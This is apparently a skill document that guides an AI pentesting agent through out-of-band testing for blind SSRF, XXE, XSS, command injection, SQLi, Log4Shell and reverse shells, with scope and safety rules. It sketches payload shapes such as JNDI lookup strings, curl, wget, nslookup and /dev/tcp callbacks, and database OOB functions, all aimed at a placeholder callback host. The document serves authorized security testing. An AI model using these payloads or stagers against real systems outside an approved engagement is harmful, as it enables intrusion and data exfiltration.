---
name: oob-blind-testing
description: "Invoke when testing blind or second-order bugs needing out-of-band confirmation (SSRF, XXE, XSS, command injection/RCE, SSTI, OOB SQLi, Log4Shell/JNDI, deserialization, reverse shells). Covers oob_probe allocate/payload/poll/sessions/close, DNS/HTTP(S)/SMTP/LDAP/TLS/raw ports, attribution and binding evidence to findings."
---

# OOB and blind vulnerability testing

Blind bugs produce no useful response in-band. Prove them with a callback to a
project-owned OOB endpoint and bind that interaction to the finding. An
interaction is strong evidence of execution/exfiltration, but it is **not** a
finding by itself: a worker must report the finding with its reproduction and
the server verifies the binding.

Keep legacy `dnslog` tool calls as a compatibility alias: actions `create`/`poll`/`close` map to the same project-scoped OOB service under the task's project endpoint.

## Workflow

1. **Check scope and RoE first.** Only test approved assets, inside the testing
   window, within rate limits. Callback targets are provided by the OOB node —
   never make the target call a third-party service you do not control.
2. **Allocate a probe** per test intent:
   `oob_probe(allocate, label, payload_class, target, param, note, ttl?)`
   Returns `probe_id`, `callback_domain`, `services` (protocol/port/transport/tls
   list), `expires_at`. Use a fresh probe for each parameter/vector so attribution
   stays unambiguous. `payload_class` examples: `blind_ssrf`, `blind_xxe`,
   `blind_xss`, `blind_cmd`, `blind_ssti`, `blind_sqli`, `log4shell`,
   `deserialization`, `reverse_shell`, `ai_indirect_prompt_injection`.
   `reverse_shell` requires an `interactive: true` listener in `services`.
3. **Render the payload** with
   `oob_probe(payload, probe_id, template|payload_class)` and adapt it to context
   (URL/XML/JSON/HTML/header/template syntax). Keep the probe's callback hostname
   intact. The library is code-owned/versioned; do not invent server-side templates.
4. **Deliver once (or minimally) to the candidate input.** Prefer a unique marker
   in the payload. Never include real secrets or destructive commands; exfiltrate
   only a constant canary (or the minimum needed for impact proof).
5. **Wait and poll** with `oob_probe(poll, probe_id)` (or task-level
   `since` cursor). Callbacks may be delayed by queues, caches, cron jobs or DNS
   TTLs; for second-order bugs wait and retry polling. Polling is cheap; do not
   fire repeated payloads just because the first poll was empty.
6. **Interpret interactions**:
   - `attribution=token`: the callback carried the probe token (including the
     `OOB1:<token>` sentinel on a shell session) → strong proof of execution.
     Check protocol and payload class are plausible for the bug.
   - `attribution=sni`: the probe token was carried in TLS SNI → strong,
     token-strength attribution. `operator_claim` comes from an operator claiming
     a quarantine session; treat it like `dns_ip_time` (confirmation required).
   - `origin_exchange_id`: the traffic recorder matched the token in a recorded
     outgoing exchange → the exact request that carried the payload is known.
     With `origin_ambiguous=true` or conflicting exchanges, do not claim a unique
     emitter; seek operator confirmation.
   - `attribution=dns_ip_time`: tokenless raw TCP/UDP callback correlated only by
     source IP and a recent DNS lookup → heuristic; requires operator confirmation
     and cannot be sole proof.
   - Repeated identical callbacks are deduplicated for planner wake-up but remain
     separate timeline events; report representative interaction ids.
7. **Report and bind**:
   `report_finding(..., oob_interaction_ids=[...])` with normal reproducibility,
   impact and trace evidence. Include why the callback proves the claimed bug
   (e.g. the payload was in an XML external entity and the node saw an HTTP fetch
   from the target's egress). The server checks project/task ownership, class/
   protocol plausibility, origin exchange contents where present, and pins the
   interactions. Then `update_finding_report` with the report; use
   `bind_finding_traffic` if an in-band request/response is also proof.
8. **Close the probe** (`oob_probe(close, probe_id)`) when done or if the test
   is abandoned. Probes expire automatically (default TTL applies). Closing a
   probe also terminates live reverse-shell sessions attributed to it.
9. **Reverse-shell callbacks (RCE proof):** with an interactive raw TCP/TLS
   listener and RoE permission, allocate `payload_class='reverse_shell'`, render
   a code-owned stager (`oob_probe(payload, probe_id, template='shell_bash'|...)`)
   that emits the sentinel `OOB1:<token>` (or token SNI), deliver it, and poll
   sessions with `oob_probe(sessions, probe_id)`. Only the operator attaches the
   console (Project → OOB → Sessions); agents never send shell input. Read
   `reverse-shell-callbacks` before using this.

## Choosing protocol and port

The operator configures listeners on any TCP/UDP port. `services` in the
allocation tells you what is actually reachable — pick from it, do not assume
53/80/443 exist. DNS (UDP/TCP 53 or custom) and HTTP(S) are the most likely to
egress; only use SMTP/LDAP/TLS/raw if a protocol-owned listener is listed.

| Protocol / mode | Best for | Payload shape examples (adapt/encode for context) |
| --- | --- | --- |
| DNS (`dns`, udp/tcp) | Everything with resolver egress: blind SSRF hostnames, XXE external DTD, command injection (`nslookup`/`dig`), Log4Shell, blind XSS, blind SQLi DNS exfil, OAST | `<token>.<project>.<base>`; data labels `<data>.<token>.<project>.<base>` (≤63 chars per label, ≤253 total) |
| HTTP / HTTPS (`http`, `https`) | SSRF, XXE external DTD/parameter entities, blind XSS collector, webhook/URL fetchers, SSTI/OGNL/SpEL, SQLi HTTP exfil, command injection via `curl`/`wget` | `http://<callback_domain>/<path>`, `https://...`; include a unique path per probe; Do not put real secrets in query strings |
| SMTP / SMTPS (`smtp`, `smtps`) | Mail-capable workflows, password reset/link poisoning, SSRF to mail, blind command injection with `sendmail`/`mail` | Recipient `x@<callback_domain>` or hostname in local-part; node records envelope, no relay |
| LDAP / LDAPS (`ldap`, `ldaps`) | Log4Shell/JNDI, blind deserialization (JNDI/RMI lookups), SSRF to LDAP, `ldapsearch` injection exfil | `ldap://<callback_domain>:<port>/<dn>`; node records connect/DN metadata, serves no gadgets |
| TLS / raw TCP / raw UDP | Blind command injection with `/dev/tcp`/`curl`, deserialization/other protocols, arbitrary service callbacks | `<callback_domain>` in host/SNI or payload; raw IP-only callbacks need prior DNS lookup and become `dns_ip_time` |
| Interactive raw TCP / TLS (`interactive: true`) | Reverse shells needing an operator console; RCE proof | `oob_probe(allocate, payload_class='reverse_shell')` + code-owned stager with `OOB1:<token>` sentinel or token SNI; see `reverse-shell-callbacks` |

Port selection: use a port present in `services` and reachable from the target
(e.g. JNDI LDAP uses the LDAP listener port; HTTP uses the HTTP/HTTPS listener
port even if non-standard). Standard ports are not guaranteed to be open; read
`services` and render the port into the payload when the template allows it.
Reverse shells only target entries with `interactive: true`; passive raw
listeners record limited bytes and do not provide a console.

## Hidden / blind classes and OOB hints

- **Blind SSRF**: DNS/HTTP(S) via URL parameters, redirects, webhooks, PDF/HTML
  renderers, image/url previews, import-from-URL, cloud metadata paths. Prefer a
  fresh probe host; check both DNS and HTTP. Also test metadata endpoints only
  when authorized and within RoE.
- **Blind XXE**: external DTD in `SYSTEM`/`PUBLIC`, parameter entities; OOB DNS
  and HTTP; for local file exfil use an HTTP external DTD hosting benign test
  file content (only in authorized scope); DTD in XML/SOAP/SVG/DOCX/XLSX.
  Response may be empty — rely on the callback.
- **Blind XSS**: payload rendered to an admin/back-office browser later;
  `<script src=...>`, `<img src=...>`, SVG/onload to the OOB HTTP node; use long
  TTL, poll later. Use the node's collector page if available; only canary data.
- **Blind command injection / RCE**: `nslookup <token>.<...>`, `curl`, `wget`,
  `/dev/tcp` (`ping` alone produces no observable callback). Keep syntax
  context-aware; avoid destructive commands. Callback = command executed; then
  demonstrate minimal impact. For an interactive shell only when the RoE allows
  it, use an interactive listener + `reverse_shell` probe and the
  `reverse-shell-callbacks` skill; otherwise stay with passive canaries.
- **Blind SSTI / OGNL / SpEL / EL**: DNS/HTTP callback via expression language
  primitives (`${...}`, `*{...}`, `#{...}`). Payload must be encoded for the
  template context.
- **Blind SQLi**: per-DB OOB primitives (MSSQL `xp_dirtree`/`OPENROWSET`, Oracle
  `UTL_HTTP`/`UTL_INADDR`, MySQL `LOAD_FILE('\\\\...')` UNC/DNS, PostgreSQL
  extensions/copy program if available). Only use non-destructive functions;
  prefer DNS; confirm DBMS from errors/behavior before deep exfil.
- **Log4Shell/JNDI**: `${jndi:ldap://<callback_domain>:<port>/a}` (and DNS-only
  `${jndi:dns://<callback_domain>/a}` where LDAP blocked). The node records the
  LDAP connection/DNS query; do not host or rely on remote class loading.
- **Deserialization**: Java RMI/LDAP/DNS gadget callbacks, .NET, PHP, Python
  pickle, Node serialize; only safe test gadgets in authorized environments.
- **Second-order**: stored payloads executed by cron/admin/batch later; allocate
  unique probes and poll over a longer period. Record the storage endpoint as
  evidence, then the later callback as proof.

## Interpreting results and avoiding false claims

- **No callback yet ≠ not vulnerable.** DNS/HTTP may be filtered, callbacks may be
  delayed, payloads may be encoded differently, or the OOB node may have been
  offline. Record the test, probe id, and outcome as a fact (including negative);
  retry with a different protocol/port only when justified.
- **A callback to an unintended endpoint is not proof** of the class you claimed;
  verify the protocol matches (e.g. DNS-only callback from an LDAP payload still
  proves expression evaluation, but state the actual channel observed).
- **Egress ambiguity**: a callback from a shared proxy/WAF/third party can
  originate from an intermediary. Use `origin_exchange_id` and target-specific
  markers; if origin is ambiguous, caveat it and get operator review.
- **Don't cite** interaction ids from another task/project, expired/deleted
  interactions, or invented ids. The server verifies and rejects mismatches.
- **Control test**: when practical, send a payload with an unused/control probe or
  to a benign parameter to show baseline behavior; a control callback with no
  execution path is not a finding.
- **Pinning**: interaction evidence bound to a finding is pinned against the
  default 7-day retention; unbound interactions expire and are pruned. Bind before
  retention lapses; if evidence expired, re-test rather than claiming the old hit.

## Finding verification and evidence rules

`report_finding` accepts `oob_interaction_ids` (use real ids). The server:

1. requires every interaction to belong to the same project (task match preferred);
2. checks a protocol/class plausibility table (SSRF → DNS/HTTP(S)/SMTP/TCP;
   XXE → HTTP/DNS; Log4Shell/JNDI → LDAP/DNS/TLS; blind XSS → HTTP(S);
   command/SSTI/SQLi → DNS/HTTP/raw). A `shell_session` interaction must be
   `tcp`/`tls` and the finding class must claim execution (RCE/command
   injection/deserialization-RCE/SSTI-RCE/Log4Shell); a shell session never
   proves SSRF/XXE/XSS/SQLi;
3. re-reads any bound origin exchange/snapshot and verifies the token is present
   in the actual recorded outgoing request (not in model text). For a shell
   session, the stager must match the probe's interactive listener, and delivery
   without a recorded exchange needs an operator confirmation/note;
4. requires operator confirmation for heuristic `dns_ip_time`, `operator_claim`,
   ambiguous emitters, or ambiguous origin; `sni` is token-strength;
5. requires a shell session to be closed (`closed`/`killed`/`expired`) with its
   transcript available (or truncated with a note) before binding; a live or
   `lost` session with no transcript cannot be sole proof;
6. pins the interaction metadata and raw body/blob (including the linked shell
   session and transcript) until the finding is unbound/deleted; the report
   should quote the redacted interaction summary / sanitized transcript excerpt.

An OOB fact alone never satisfies `prove_goal`; a finding with verified bound
interaction evidence (and traffic where applicable) does. Follow the
`finding-evidence` skill for report wording and `prove_goal` rules.

## Safety and cleanup

- Payloads are inert markers + minimal canary exfil. Never exfiltrate real user
  data, credentials or secrets; if the target returns sensitive data unexpectedly,
  stop, do not save more than needed, and tell the operator.
- Do not use OOB nodes as relays, proxies, or payload hosts; they only observe.
  Reverse-shell sessions are forwarded bytes between the operator's console and
  the target; the node executes nothing itself.
- Keep callbacks within the authorized engagement window; polls after window end
  are read-only. Interactive console attach is refused outside Testing/Retest,
  outside the window, when RoE denies interactive access, or for out-of-scope or
  denied remote IPs.
- Agents never attach consoles, send shell input, terminate, or claim sessions.
- Close probes/terminate live shells when finished; delete stray interaction or
  session data via the UI only when it is not pinned and the operator asks
  (retention default is 7 days).
